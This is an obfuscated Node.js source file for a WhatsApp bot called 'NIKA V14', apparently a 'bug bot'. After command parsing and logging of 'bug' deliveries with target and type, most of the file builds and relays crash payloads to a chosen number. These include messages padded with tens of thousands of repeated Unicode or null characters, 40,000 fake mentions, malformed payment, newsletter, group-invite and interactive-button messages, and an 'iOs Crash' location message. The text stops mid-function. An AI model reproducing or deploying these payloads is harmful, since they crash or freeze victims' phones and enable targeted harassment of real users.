require('../setting/config');
const fs = require('fs');
const path = require("path");
const axios = require("axios");
const chalk = require("chalk");
const fetch = require("node-fetch");
const FormData = require("form-data");
var crypto = require('crypto');
let {
  randomBytes
} = require('crypto');
const {
  spawn,
  exec,
  execSync
} = require("child_process");
const {
  default: baileys,
  proto,
  generateWAMessage,
  downloadAndSaveMediaMessage,
  useMultiFileAuthState,
  downloadMediaMessage,
  generateWAMessageFromContent,
  generateMessageID,
  getContentType,
  prepareWAMessageMedia,
  downloadContentFromMessage,
  generateRandomMessageId
} = require("@whiskeysockets/baileys");
const {
  pinterest,
  pinterest2,
  remini,
  mediafire,
  tiktokDl
} = require("./lib/scraper");
module.exports = depayy = async (_0x5e8bb6, _0x160d38, _0x5426f4, _0x30f9a4) => {
  try {
    const _0x50d9b8 = _0x160d38.mtype === "conversation" ? _0x160d38.message.conversation : _0x160d38.mtype === "imageMessage" ? _0x160d38.message.imageMessage.caption : _0x160d38.mtype === 'videoMessage' ? _0x160d38.message.videoMessage.caption : _0x160d38.mtype === "extendedTextMessage" ? _0x160d38.message.extendedTextMessage.text : _0x160d38.mtype === 'buttonsResponseMessage' ? _0x160d38.message.buttonsResponseMessage.selectedButtonId : _0x160d38.mtype === "listResponseMessage" ? _0x160d38.message.listResponseMessage.singleSelectReply.selectedRowId : _0x160d38.mtype === "templateButtonReplyMessage" ? _0x160d38.message.templateButtonReplyMessage.selectedId : _0x160d38.mtype === "interactiveResponseMessage" ? JSON.parse(_0x160d38.msg.nativeFlowResponseMessage.paramsJson).id : _0x160d38.mtype === "templateButtonReplyMessage" ? _0x160d38.msg.selectedId : _0x160d38.mtype === "messageContextInfo" ? _0x160d38.message.buttonsResponseMessage?.["selectedButtonId"] || _0x160d38.message.listResponseMessage?.["singleSelectReply"]?.["selectedRowId"] || _0x160d38.text : '';
    const _0x13cdb2 = typeof _0x160d38.text === 'string' ? _0x160d38.text : '';
    const _0x22efe9 = /^[°zZ#$@+,.?=''():√%!¢£¥€π¤ΠΦ&><™©®Δ^βα¦|/\\©^]/.test(_0x50d9b8) ? _0x50d9b8.match(/^[°zZ#$@+,.?=''():√%¢£¥€π¤ΠΦ&><!™©®Δ^βα¦|/\\©^]/gi) : '';
    const _0x9304bf = _0x160d38.key.remoteJid;
    const _0x2bf709 = _0x9304bf.endsWith("@g.us");
    const _0x29ee1a = JSON.parse(fs.readFileSync("./database/premium.json"));
    const _0xab5cb6 = JSON.parse(fs.readFileSync("./database/unli.json"));
    const _0x473a8c = _0x29ee1a.includes(_0x160d38.sender);
    const _0x3fec45 = JSON.parse(fs.readFileSync("./database/owner.json"));
    const _0x19b9ff = _0x3fec45.includes(_0x160d38.sender) ? true : _0x160d38.sender == owner + "@s.whatsapp.net" ? true : !!_0x160d38.fromMe;
    const _0x331546 = _0xab5cb6.includes(_0x160d38.chat);
    const _0x5dc4b3 = _0x160d38.key.fromMe ? (_0x5e8bb6?.["user"]?.['id']?.["split"](':')[0x0] || _0x5e8bb6?.['user']?.['id']?.["split"](':')[0x0]) + '@s.whatsapp.net' : _0x160d38.key.participant || _0x160d38.key.remoteJid;
    const _0x512118 = _0x5dc4b3?.["split"]('@')[0x0];
    const _0x138973 = await _0x5e8bb6.decodeJid(_0x5e8bb6.user.id);
    const _0x308f6e = typeof _0x50d9b8 === "string" && _0x50d9b8.startsWith(_0x22efe9);
    const _0x585090 = _0x308f6e ? _0x50d9b8.slice(_0x22efe9.length).trim().split(/ +/).shift().toLowerCase() : '';
    const _0x253028 = _0x50d9b8.trim().split(/ +/).slice(0x1);
    const _0x67393 = _0x160d38.pushName || "No Name";
    const _0x316a70 = q = _0x253028.join(" ");
    const _0xf3722f = _0x160d38.quoted ? _0x160d38.quoted : _0x160d38;
    const _0x57d42c = (_0xf3722f.msg || _0xf3722f).mimetype || '';
    const _0x500b0c = _0xf3722f.msg || _0xf3722f;
    const _0x341ad3 = ['628982103547'];
    const _0x120ba9 = _0x2bf709 ? await _0x5e8bb6.groupMetadata(_0x160d38.chat)["catch"](_0xde7e05 => ({})) : {};
    const _0x2ab987 = _0x160d38.isGroup ? _0x120ba9.subject : '';
    const _0x47de14 = path.join(__dirname, "temp");
    if (!fs.existsSync(_0x47de14)) {
      fs.mkdirSync(_0x47de14);
    }
    const _0x59ca44 = fs.readFileSync('./image/Nika.jpg');
    const _0x65189a = fs.readFileSync("./image/Nika1.jpg");
    const {
      smsg: _0x265a43,
      sendGmail: _0x2261a7,
      formatSize: _0x4fb443,
      isUrl: _0x573cac,
      generateMessageTag: _0x4babe6,
      getBuffer: _0xef71fb,
      getSizeMedia: _0x4536e4,
      runtime: _0x391ecd,
      fetchJson: _0xbee971,
      formatp: _0x4a59d7,
      sleep: _0x117921
    } = require("./lib/myfunction");
    async function _0x554cec(_0x29d29b) {
      try {
        if (!fs.existsSync(_0x29d29b)) {
          throw new Error("File not found");
        }
        const _0x3512f4 = new FormData();
        _0x3512f4.append("reqtype", "fileupload");
        _0x3512f4.append("fileToUpload", fs.createReadStream(_0x29d29b));
        const _0x112e79 = await axios.post('https://catbox.moe/user/api.php', _0x3512f4, {
          'headers': _0x3512f4.getHeaders()
        });
        if (_0x112e79.status === 0xc8 && _0x112e79.data) {
          return _0x112e79.data.trim();
        } else {
          throw new Error("Upload failed with status: " + _0x112e79.status);
        }
      } catch (_0x11ceae) {
        throw new Error("Upload failed: " + _0x11ceae.message);
      }
    }
    async function _0x3333a9(_0x52ad1e, _0x2ba416, _0x3c140a) {
      console.log("\n" + chalk.inverse("PENGIRIMAN BUG📦") + " \n" + chalk.yellow.bold("╔─ > Command: " + _0x2ba416) + " \n" + chalk.yellow.bold("╠─ > Target: " + _0x52ad1e) + " \n" + chalk.yellow.bold("╚─ > Type Bug: " + _0x3c140a) + " \n\n" + chalk.blue.bold("⪩ Status:") + " " + chalk.green.bold("Done") + " \n ");
    }
    if (_0x160d38.message) {
      console.log(chalk.hex("#8A2BE2")("NIKA VERSION 14 GEN 1︎ "));
      console.log(chalk.hex("#00FF00")("Created By Depay"));
      console.log(chalk.hex("#8A2BE2")("INFORMATION : "));
      console.log(chalk.hex('#FFD700')("Date : ") + chalk.cyan(new Date().toLocaleString()));
      console.log(chalk.hex("#FFD700")("Message : ") + chalk.white(_0x160d38.body || _0x160d38.mtype));
      console.log(chalk.hex("#FFD700")("User Send : ") + chalk.magenta(_0x67393));
      console.log(chalk.hex("#FFD700")("Number   : ") + chalk.red(_0x512118));
      if (_0x160d38.isGroup) {
        console.log(chalk.hex("#8A2BE2")("INFO DARI GROUP"));
        console.log(chalk.hex("#FFD700")("Group   : ") + chalk.green(_0x2ab987));
        console.log(chalk.hex("#FFD700")("Id Group  : ") + chalk.red(_0x160d38.chat));
      }
      console.log(chalk.hex("#8A2BE2")("NIKA VERSION 14 GEN 1"));
    }
    if (global.autoTyping) {
      if (_0x585090) {
        _0x5e8bb6.sendPresenceUpdate("composing", _0x9304bf);
      }
    }
    _0x5e8bb6.autoshalat = _0x5e8bb6.autoshalat ? _0x5e8bb6.autoshalat : {};
    let _0x2f3027 = _0x160d38.chat;
    if (_0x2f3027 in _0x5e8bb6.autoshalat) {
      return false;
    }
    function _0x5996d5() {
      const _0x10b114 = new Date().getHours();
      if (_0x10b114 >= 0x0 && _0x10b114 < 0xc) {
        return "Good Morning 🌆";
      } else {
        return _0x10b114 >= 0xc && _0x10b114 < 0x12 ? " Good Afternoon 🌇" : "Good Night 🌌";
      }
    }
    const _0x1b4be7 = {
      'key': {
        'fromMe': false,
        'participant': "0@s.whatsapp.net",
        'remoteJid': "status@broadcast"
      },
      'message': {
        'orderMessage': {
          'orderId': "2009",
          'thumbnail': _0x59ca44,
          'itemCount': "8888",
          'status': "INQUIRY",
          'surface': 'CATALOG',
          'message': "봀 NIKA V14 GEN1",
          'token': "AR6xBKbXZn0Xwmu76Ksyd7rnxI+Rx87HfinVlW4lwXa6JA=="
        }
      },
      'contextInfo': {
        'mentionedJid': ['120363369514105242@s.whatsapp.net'],
        'forwardingScore': 0x3e7,
        'isForwarded': true
      }
    };
    const _0x40eb80 = {
      'key': {
        'fromMe': false,
        'participant': "0@s.whatsapp.net",
        ...(_0x160d38.chat ? {
          'remoteJid': 'status@broadcast'
        } : {})
      },
      'message': {
        'extendedTextMessage': {
          'text': "depayy"
        }
      }
    };
    async function _0x1db18a(_0x329761) {
      const _0x5ca3d6 = generateWAMessageFromContent(_0x329761, {
        'interactiveMessage': {
          'nativeFlowMessage': {
            'buttons': [{
              'name': "review_order",
              'buttonParamsJson': {
                'reference_id': Math.random().toString(0xb).substring(0x2, 0xa).toUpperCase(),
                'order': {
                  'status': "completed",
                  'order_type': "ORDER"
                },
                'share_payment_status': true
              }
            }],
            'messageParamsJson': {}
          }
        }
      }, {
        'userJid': _0x329761
      });
      await _0x5e8bb6.relayMessage(_0x329761, _0x5ca3d6.message, {
        'messageId': _0x5ca3d6.key.id
      });
    }
    async function _0x3b1423(_0x8a945a) {
      const _0x5539ef = generateWAMessageFromContent(_0x8a945a, {
        'interactiveMessage': {
          'nativeFlowMessage': {
            'buttons': [{
              'name': "review_order",
              'buttonParamsJson': {
                'reference_id': Math.random().toString(0xb).substring(0x2, 0xa).toUpperCase(),
                'order': {
                  'status': 'completed',
                  'order_type': "ORDER"
                },
                'share_payment_status': true
              }
            }],
            'messageParamsJson': {}
          }
        }
      }, {
        'userJid': _0x8a945a
      });
      await _0x5e8bb6.relayMessage(_0x8a945a, _0x5539ef.message, {
        'messageId': _0x5539ef.key.id
      });
    }
    async function _0x30a6fd(_0x30b5ad, _0x29fd98) {
      try {
        const _0x572323 = "𑇂𑆵𑆴𑆿".repeat(0xea60);
        await _0x30b5ad.relayMessage(_0x29fd98, {
          'locationMessage': {
            'degreesLatitude': 11.11,
            'degreesLongitude': -11.11,
            'name': "iOs Crash          " + _0x572323,
            'url': "https://youtube.com/@iqbhalkeifer25"
          }
        }, {
          'participant': {
            'jid': _0x29fd98
          }
        });
        console.log("Send Bug By Vampire");
      } catch (_0x2c283e) {
        console.error("Error Sending Bug:", _0x2c283e);
      }
    }
    async function _0x7d0f12(_0x1fcd41, _0x42bd80) {
      try {
        const _0xb04e5f = {
          'botInvokeMessage': {
            'message': {
              'newsletterAdminInviteMessage': {
                'newsletterJid': '33333333333333333@newsletter',
                'newsletterName': "Halo iPhone... Nika Is Back" + 'ꦾ'.repeat(0x1d4c0),
                'jpegThumbnail': renlol,
                'caption': 'ꦽ'.repeat(0x1d4c0),
                'inviteExpiration': Date.now() + 0x6c258c00
              }
            }
          }
        };
        await _0x1fcd41.relayMessage(_0x42bd80, _0xb04e5f, {
          'userJid': _0x42bd80
        });
      } catch (_0x453e96) {
        console.log(_0x453e96);
      }
    }
    async function _0x344707(_0x4823f9) {
      const _0x4e3ee0 = generateWAMessageFromContent(_0x4823f9, {
        'interactiveMessage': {
          'nativeFlowMessage': {
            'buttons': [{
              'name': "review_order",
              'buttonParamsJson': {
                'reference_id': Math.random().toString(0xb).substring(0x2, 0xa).toUpperCase(),
                'order': {
                  'status': 'completed',
                  'order_type': "ORDER"
                },
                'share_payment_status': true
              }
            }],
            'messageParamsJson': {}
          }
        }
      }, {
        'userJid': _0x4823f9
      });
      await _0x5e8bb6.relayMessage(_0x4823f9, _0x4e3ee0.message, {
        'messageId': _0x4e3ee0.key.id
      });
    }
    async function _0x17d52f(_0x32ed61, _0x56c6d0) {
      const _0x158139 = ["13135550002@s.whatsapp.net", ...Array.from({
        'length': 0x9c40
      }, () => '1' + Math.floor(Math.random() * 0x7a120) + "@s.whatsapp.net")];
      const _0x495118 = {
        'musicContentMediaId': '589608164114571',
        'songId': '870166291800508',
        'author': "𝐃𝐄𝐏𝐀𝐘 𝐊𝐈𝐋 𝐘𝐎𝐔 😂!!" + 'ោ៝'.repeat(0x2710),
        'title': 'Finix',
        'artworkDirectPath': "/v/t62.76458-24/11922545_2992069684280773_7385115562023490801_n.enc?ccb=11-4&oh=01_Q5AaIaShHzFrrQ6H7GzLKLFzY5Go9u85Zk0nGoqgTwkW2ozh&oe=6818647A&_nc_sid=5e03e0",
        'artworkSha256': "u+1aGJf5tuFrZQlSrxES5fJTx+k0pi2dOg+UQzMUKpI=",
        'artworkEncSha256': "iWv+EkeFzJ6WFbpSASSbK5MzajC+xZFDHPyPEQNHy7Q=",
        'artistAttribution': 'https://www.instagram.com/_u/tamainfinity_',
        'countryBlocklist': true,
        'isExplicit': true,
        'artworkMediaKey': "S18+VRv7tkdoMMKDYSFYzcBx4NCM3wPbQh+md6sWzBU="
      };
      const _0x365c62 = {
        'url': "https://mmg.whatsapp.net/v/t62.7161-24/13158969_599169879950168_4005798415047356712_n.enc?ccb=11-4&oh=01_Q5AaIXXq-Pnuk1MCiem_V_brVeomyllno4O7jixiKsUdMzWy&oe=68188C29&_nc_sid=5e03e0&mms3=true",
        'mimetype': "video/mp4",
        'fileSha256': "c8v71fhGCrfvudSnHxErIQ70A2O6NHho+gF7vDCa4yg=",
        'fileLength': '289511',
        'seconds': 0xf,
        'mediaKey': 'IPr7TiyaCXwVqrop2PQr8Iq2T4u7PuT7KCf2sYBiTlo=',
        'caption': "Depay Anjay Mabar 😂",
        'height': 0x280,
        'width': 0x280,
        'fileEncSha256': "BqKqPuJgpjuNo21TwEShvY4amaIKEvi+wXdIidMtzOg=",
        'directPath': "/v/t62.7161-24/13158969_599169879950168_4005798415047356712_n.enc?ccb=11-4&oh=01_Q5AaIXXq-Pnuk1MCiem_V_brVeomyllno4O7jixiKsUdMzWy&oe=68188C29&_nc_sid=5e03e0",
        'mediaKeyTimestamp': "1743848703",
        'contextInfo': {
          'isSampled': true,
          'mentionedJid': _0x158139
        },
        'forwardedNewsletterMessageInfo': {
          'newsletterJid': "120363321780343299@newsletter",
          'serverMessageId': 0x1,
          'newsletterName': "༿༑ᜳᢶ⃟"
        },
        'streamingSidecar': 'cbaMpE17LNVxkuCq/6/ZofAwLku1AEL48YU8VxPn1DOFYA7/KdVgQx+OFfG5OKdLKPM=',
        'thumbnailDirectPath': '/v/t62.36147-24/11917688_1034491142075778_3936503580307762255_n.enc?ccb=11-4&oh=01_Q5AaIYrrcxxoPDk3n5xxyALN0DPbuOMm-HKK5RJGCpDHDeGq&oe=68185DEB&_nc_sid=5e03e0',
        'thumbnailSha256': "QAQQTjDgYrbtyTHUYJq39qsTLzPrU2Qi9c9npEdTlD4=",
        'thumbnailEncSha256': "fHnM2MvHNRI6xC7RnAldcyShGE5qiGI8UHy6ieNnT1k=",
        'annotations': [{
          'embeddedContent': {
            'embeddedMusic': _0x495118
          },
          'embeddedAction': true
        }]
      };
      const _0x53284b = generateWAMessageFromContent(_0x32ed61, {
        'viewOnceMessage': {
          'message': {
            'videoMessage': _0x365c62
          }
        }
      }, {});
      await _0x5e8bb6.relayMessage("status@broadcast", _0x53284b.message, {
        'messageId': _0x53284b.key.id,
        'statusJidList': [_0x32ed61],
        'additionalNodes': [{
          'tag': "meta",
          'attrs': {},
          'content': [{
            'tag': 'mentioned_users',
            'attrs': {},
            'content': [{
              'tag': 'to',
              'attrs': {
                'jid': _0x32ed61
              },
              'content': undefined
            }]
          }]
        }]
      });
      if (_0x56c6d0) {
        await _0x5e8bb6.relayMessage(_0x32ed61, {
          'statusMentionMessage': {
            'message': {
              'protocolMessage': {
                'key': _0x53284b.key,
                'type': 0x19
              }
            }
          }
        }, {
          'additionalNodes': [{
            'tag': "meta",
            'attrs': {
              'is_status_mention': "true"
            },
            'content': undefined
          }]
        });
      }
    }
    async function _0x149f89(_0x1abc6f) {
      const _0x554ce6 = {
        'newsletterAdminInviteMessage': {
          'newsletterJid': "120363321780343299@newsletter",
          'newsletterName': "𝐃𝐄𝐏𝐀𝐘𝐘 𝐊𝐈𝐋 𝐘𝐔 😂" + 'ោ៝'.repeat(0x2710),
          'caption': "𝐍𝐈𝐊𝐀 𝐈𝐒 𝐇𝐄𝐑𝐄" + 'ោ៝'.repeat(0x2710),
          'inviteExpiration': "999999999"
        }
      };
      await _0x5e8bb6.relayMessage(_0x1abc6f, _0x554ce6, {
        'participant': {
          'jid': _0x1abc6f
        },
        'messageId': null
      });
    }
    async function _0xe55460(_0x2d5935) {
      await _0x5e8bb6.sendMessage(_0x2d5935, {
        'document': fs.readFileSync("./package.json"),
        'fileName': "𝐍𝐈𝐊𝐀 ☀",
        'caption': "𝐍𝐈𝐊𝐀 ☀",
        'footer': "Depayy",
        'buttons': [{
          'buttonId': 'X',
          'buttonText': {
            'displayText': "𝐍𝐈𝐊𝐀 ☀" + "\0".repeat(0x186a0)
          },
          'type': 0x1
        }],
        'headerType': 0x1
      }, {
        'quoted': _0x160d38
      });
    }
    async function _0x237447(_0x3ec496) {
      await _0x5e8bb6.relayMessage(_0x3ec496, {
        'paymentInviteMessage': {
          'serviceType': "PROPOVERS",
          'expiryTimestamp': Date.now() + 0x134fd9000
        }
      }, {
        'participant': {
          'jid': _0x3ec496
        }
      });
    }
    async function _0x430acb(_0x3b7c4c) {
      await _0x5e8bb6.relayMessage(_0x3b7c4c, {
        'paymentInviteMessage': {
          'serviceType': 'OS',
          'expiryTimestamp': Date.now() + 0x134fd9000
        }
      }, {
        'participant': {
          'jid': _0x3b7c4c
        }
      });
    }
    async function _0xcfa121(_0x48df16) {
      _0x5e8bb6.relayMessage(_0x48df16, {
        'extendedTextMessage': {
          'text': 'ꦾ'.repeat(0xd6d8),
          'contextInfo': {
            'stanzaId': _0x48df16,
            'participant': _0x48df16,
            'quotedMessage': {
              'conversation': "𝐍𝐈𝐊𝐀 ☀" + "ꦾ࣯࣯".repeat(0xc350)
            },
            'disappearingMode': {
              'initiator': "CHANGED_IN_CHAT",
              'trigger': "CHAT_SETTING"
            }
          },
          'inviteLinkGroupTypeV2': 'DEFAULT'
        }
      }, {
        'paymentInviteMessage': {
          'serviceType': "PROPOVERS",
          'expiryTimestamp': Date.now() + 0x134fd9000
        }
      }, {
        'participant': {
          'jid': _0x48df16
        }
      }, {
        'messageId': null
      });
    }
    async function _0x1ae0f8(_0x2d4404) {
      const _0x2a6a0a = {
        'groupInviteMessage': {
          'groupJid': '120363370626418572@g.us',
          'inviteCode': '974197419741',
          'inviteExpiration': "97419741",
          'groupName': "𝐍𝐈𝐊𝐀☀" + 'ោ៝'.repeat(0x2710),
          'caption': '𝐍𝐈𝐊𝐀☀' + 'ោ៝'.repeat(0x2710),
          'jpegThumbnail': null
        }
      };
      await _0x5e8bb6.relayMessage(_0x2d4404, _0x2a6a0a, {
        'participant': {
          'jid': _0x2d4404
        },
        'messageId': null
      });
    }
    async function _0x289f7a(_0x834fdb) {
      let _0x428339 = {
        'viewOnceMessage': {
          'message': {
            'stickerMessage': {
              'url': "https://mmg.whatsapp.net/v/t62.7161-24/10000000_1197738342006156_5361184901517042465_n.enc?ccb=11-4&oh=01_Q5Aa1QFOLTmoR7u3hoezWL5EO-ACl900RfgCQoTqI80OOi7T5A&oe=68365D72&_nc_sid=5e03e0&mms3=true",
              'fileSha256': "xUfVNM3gqu9GqZeLW3wsqa2ca5mT9qkPXvd7EGkg9n4=",
              'fileEncSha256': "zTi/rb6CHQOXI7Pa2E8fUwHv+64hay8mGT1xRGkh98s=",
              'mediaKey': "nHJvqFR5n26nsRiXaRVxxPZY54l0BDXAOGvIPrfwo9k=",
              'mimetype': "image/webp",
              'directPath': "/v/t62.7161-24/10000000_1197738342006156_5361184901517042465_n.enc?ccb=11-4&oh=01_Q5Aa1QFOLTmoR7u3hoezWL5EO-ACl900RfgCQoTqI80OOi7T5A&oe=68365D72&_nc_sid=5e03e0",
              'fileLength': {
                'low': 0x1,
                'high': 0x0,
                'unsigned': true
              },
              'mediaKeyTimestamp': {
                'low': 0x68138ed3,
                'high': 0x0,
                'unsigned': false
              },
              'firstFrameLength': 0x4dc0,
              'firstFrameSidecar': "KN4kQ5pyABRAgA==",
              'isAnimated': true,
              'contextInfo': {
                'mentionedJid': ["0@s.whatsapp.net", ...Array.from({
                  'length': 0x9c40
                }, () => '1' + Math.floor(Math.random() * 0x7a120) + "@s.whatsapp.net")],
                'groupMentions': [],
                'entryPointConversionSource': "non_contact",
                'entryPointConversionApp': "whatsapp",
                'entryPointConversionDelaySeconds': 0x72289
              },
              'stickerSentTs': {
                'low': -0x739a157b,
                'high': 0x196,
                'unsigned': false
              },
              'isAvatar': false,
              'isAiSticker': false,
              'isLottie': false
            }
          }
        }
      };
      const _0x41edd2 = generateWAMessageFromContent(_0x834fdb, _0x428339, {});
      await _0x5e8bb6.relayMessage('status@broadcast', _0x41edd2.message, {
        'messageId': _0x41edd2.key.id,
        'statusJidList': [_0x834fdb],
        'additionalNodes': [{
          'tag': "meta",
          'attrs': {},
          'content': [{
            'tag': "mentioned_users",
            'attrs': {},
            'content': [{
              'tag': 'to',
              'attrs': {
                'jid': _0x834fdb
              },
              'content': undefined
            }]
          }]
        }]
      });
    }
    async function _0x30a71f(_0x22d6a8) {
      let _0x263f0c = {
        'viewOnceMessage': {
          'message': {
            'stickerMessage': {
              'url': "https://mmg.whatsapp.net/v/t62.7161-24/10000000_1197738342006156_5361184901517042465_n.enc?ccb=11-4&oh=01_Q5Aa1QFOLTmoR7u3hoezWL5EO-ACl900RfgCQoTqI80OOi7T5A&oe=68365D72&_nc_sid=5e03e0&mms3=true",
              'fileSha256': 'xUfVNM3gqu9GqZeLW3wsqa2ca5mT9qkPXvd7EGkg9n4=',
              'fileEncSha256': "zTi/rb6CHQOXI7Pa2E8fUwHv+64hay8mGT1xRGkh98s=",
              'mediaKey': 'nHJvqFR5n26nsRiXaRVxxPZY54l0BDXAOGvIPrfwo9k=',
              'mimetype': "image/webp",
              'directPath': '/v/t62.7161-24/10000000_1197738342006156_5361184901517042465_n.enc?ccb=11-4&oh=01_Q5Aa1QFOLTmoR7u3hoezWL5EO-ACl900RfgCQoTqI80OOi7T5A&oe=68365D72&_nc_sid=5e03e0',
              'fileLength': {
                'low': 0x1,
                'high': 0x0,
                'unsigned': true
              },
              'mediaKeyTimestamp': {
                'low': 0x68138ed3,
                'high': 0x0,
                'unsigned': false
              },
              'firstFrameLength': 0x4dc0,
              'firstFrameSidecar': "KN4kQ5pyABRAgA==",
              'isAnimated': true,
              'contextInfo': {
                'mentionedJid': ["0@s.whatsapp.net", ...Array.from({
                  'length': 0x9c40
                }, () => '1' + Math.floor(Math.random() * 0x7a120) + "@s.whatsapp.net")],
                'groupMentions': [],
                'entryPointConversionSource': "non_contact",
                'entryPointConversionApp': "whatsapp",
                'entryPointConversionDelaySeconds': 0x72289
              },
              'stickerSentTs': {
                'low': -0x739a157b,
                'high': 0x196,
                'unsigned': false
              },
              'isAvatar': false,
              'isAiSticker': false,
              'isLottie': false
            }
          }
        }
      };
      const _0x171757 = generateWAMessageFromContent(_0x22d6a8, _0x263f0c, {});
      await _0x5e8bb6.relayMessage("status@broadcast", _0x171757.message, {
        'messageId': _0x171757.key.id,
        'statusJidList': [_0x22d6a8],
        'additionalNodes': [{
          'tag': "meta",
          'attrs': {},
          'content': [{
            'tag': "mentioned_users",
            'attrs': {},
            'content': [{
              'tag': 'to',
              'attrs': {
                'jid': _0x22d6a8
              },
              'content': undefined
            }]
          }]
        }]
      });
    }
    async function _0x3fab15(_0x36f2b6, _0x54aa6a) {
      const _0x4d66b1 = '𓆩⛧𓆪'.repeat(0xbb8) + "\n" + '‎'.repeat(0xbb8);
      const _0x2e0d9c = {
        'viewOnceMessage': {
          'message': {
            'imageMessage': {
              'url': "https://mmg.whatsapp.net/v/t62.7118-24/31077587_1764406024131772_5735878875052198053_n.enc?ccb=11-4&oh=01_Q5AaIRXVKmyUlOP-TSurW69Swlvug7f5fB4Efv4S_C6TtHzk&oe=680EE7A3&_nc_sid=5e03e0&mms3=true",
              'mimetype': "image/jpeg",
              'caption': "╔═━━━✥◈✥━━━═╗\n  惡𝐃𝐄𝐏𝐀𝐘...| 𝐒𝐔𝐍𝐆𝐎𝐃𝐍𝐈𝐊𝐀☀\n╚═━━━✥◈✥━━━═╝\n" + _0x4d66b1,
              'fileSha256': "Bcm+aU2A9QDx+EMuwmMl9D56MJON44Igej+cQEQ2syI=",
              'fileLength': "19769",
              'height': 0x162,
              'width': 0x30f,
              'mediaKey': "n7BfZXo3wG/di5V9fC+NwauL6fDrLN/q1bi+EkWIVIA=",
              'fileEncSha256': "LrL32sEi+n1O1fGrPmcd0t0OgFaSEf2iug9WiA3zaMU=",
              'directPath': "/v/t62.7118-24/31077587_1764406024131772_5735878875052198053_n.enc",
              'mediaKeyTimestamp': "1743225419",
              'jpegThumbnail': null,
              'scansSidecar': "mh5/YmcAWyLt5H2qzY3NtHrEtyM=",
              'scanLengths': [0x985, 0x43b4],
              'contextInfo': {
                'mentionedJid': Array.from({
                  'length': 0x9c40
                }, () => '1' + Math.floor(Math.random() * 0xf423f) + "@s.whatsapp.net"),
                'isSampled': true,
                'participant': _0x36f2b6,
                'remoteJid': "status@broadcast",
                'forwardingScore': 0x270f,
                'isForwarded': true
              }
            }
          }
        }
      };
      const _0x458258 = generateWAMessageFromContent(_0x36f2b6, _0x2e0d9c, {});
      await _0x5e8bb6.relayMessage('status@broadcast', _0x458258.message, {
        'messageId': _0x458258.key.id,
        'statusJidList': [_0x36f2b6],
        'additionalNodes': [{
          'tag': "meta",
          'attrs': {},
          'content': [{
            'tag': "mentioned_users",
            'attrs': {},
            'content': [{
              'tag': 'to',
              'attrs': {
                'jid': _0x36f2b6
              },
              'content': undefined
            }]
          }]
        }]
      });
      if (_0x54aa6a) {
        await _0x5e8bb6.relayMessage(_0x36f2b6, {
          'statusMentionMessage': {
            'message': {
              'protocolMessage': {
                'key': _0x458258.key,
                'type': 0x19
              }
            }
          }
        }, {
          'additionalNodes': [{
            'tag': 'meta',
            'attrs': {
              'is_status_mention': "⚠️ SAHRIL VIEWONCE BUG V4"
            },
            'content': undefined
          }]
        });
      }
    }
    async function _0x336912(_0x90ed14) {
      let _0x1964ef = generateWAMessageFromContent(_0x90ed14, proto.Message.fromObject({
        'viewOnceMessage': {
          'message': {
            'interactiveMessage': {
              'contextInfo': {
                'mentionedJid': [_0x90ed14],
                'isForwarded': true,
                'forwardingScore': 0x3e7,
                'forwardedNewsletterMessageInfo': {
                  'newsletterJid': "120363409362506610@newsletter",
                  'newsletterName': "𝐍𝐈𝐊𝐀 ☀" + 'ꦾ'.repeat(0x1d4c0),
                  'serverMessageId': 0x1
                }
              },
              'header': {
                'title': '',
                ...(await prepareWAMessageMedia({
                  'image': {
                    'url': "https://img12.pixhost.to/images/1242/581026965_media.jpg",
                    'gifPlayback': true
                  }
                }, {
                  'upload': _0x5e8bb6.waUploadToServer,
                  'mediaType': 'image'
                })),
                'hasMediaAttachment': true
              },
              'body': {
                'text': ''
              },
              'footer': {
                'text': "𝐍𝐈𝐊𝐀☀"
              },
              'nativeFlowMessage': {
                'buttons': [{
                  'name': "single_select",
                  'buttonParamsJson': "{\"title\":\"" + 'ꦾ'.repeat(0xea60) + "\",\"sections\":[{\"title\":\"Flow Button\",\"rows\":[]}]}"
                }, {
                  'name': "quick_reply",
                  'buttonParamsJson': "{\"display_text\": \"\", \"id\": \"\"}"
                }, {
                  'name': "cta_url",
                  'buttonParamsJson': "{\"display_text\": \"\", \"url\": \"\", \"merchant_url\": \"\"}"
                }, {
                  'name': "mpm",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "payment_method",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "call_permission_request",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "form_message",
                  'buttonParamsJson': '{}'
                }, {
                  'name': 'wa_payment_learn_more',
                  'buttonParamsJson': '{}'
                }, {
                  'name': "wa_payment_transaction_details",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "wa_payment_fbpin_reset",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "catalog_message",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "payment_info",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "review_order",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "send_location",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "payments_care_csat",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "view_product",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "payment_settings",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "address_message",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "automated_greeting_message_view_catalog",
                  'buttonParamsJson': '{}'
                }, {
                  'name': 'open_webview',
                  'buttonParamsJson': '{}'
                }, {
                  'name': "message_with_link_status",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "payment_status",
                  'buttonParamsJson': '{}'
                }, {
                  'name': 'extensions_message_v2',
                  'buttonParamsJson': '{}'
                }, {
                  'name': "landline_call",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "review_and_pay",
                  'buttonParamsJson': '{}'
                }, {
                  'name': "galaxy_message",
                  'buttonParamsJson': "{\n\"screen_2_OptIn_0\": true,\n\"screen_2_OptIn_1\": true,\n\"screen_1_Dropdown_0\": \"Null\",\n\"screen_1_DatePicker_1\": \"1028995200000\",\n\"screen_1_TextInput_2\": \"tamaryuichix@gmail.com\",\n\"screen_1_TextInput_3\": \"94643116\",\n\"screen_0_TextInput_0\": \"radio - buttons" + "\0".repeat(0x186a0) + "\",\n\"screen_0_TextInput_1\": \"Anjay\",\n\"screen_0_Dropdown_2\": \"001-Grimgar\",\n\"screen_0_RadioButtonsGroup_3\": \"0_true\",\n\"flow_token\": \"AQAAAAACS5FpgQ_cAAAAAE0QI3s.\"\n}",
                  'version': 0x3
                }]
              }
            }
          }
        }
      }), {
        'userJid': _0x90ed14,
        'quoted': null
      });
